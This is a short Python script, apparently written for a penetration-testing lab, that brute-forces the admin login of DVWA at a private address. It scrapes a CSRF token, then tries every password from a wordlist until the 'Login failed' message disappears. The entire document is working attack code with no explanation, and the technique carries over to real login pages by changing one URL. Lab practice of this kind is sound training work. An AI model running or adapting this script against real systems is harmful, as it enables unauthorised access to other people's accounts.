import requests

url = "http://192.168.56.20/dvwa/login.php"
username = "admin"
wordlist = "wordlists/dvwa.txt"

session = requests.Session()

token = session.get(url).text.split('user_token" value="')[1].split('"')[0]

with open(wordlist) as f:
    for password in f:
        password = password.strip()

        payload = {
            "username": username,
            "password": password,
            "Login": "Login",
            "user_token": token
        }

        r = session.post(url, data=payload)
        
        if "Login failed" not in r.text:
            print(f"[+] Credencial encontrada: {username}:{password}")
            break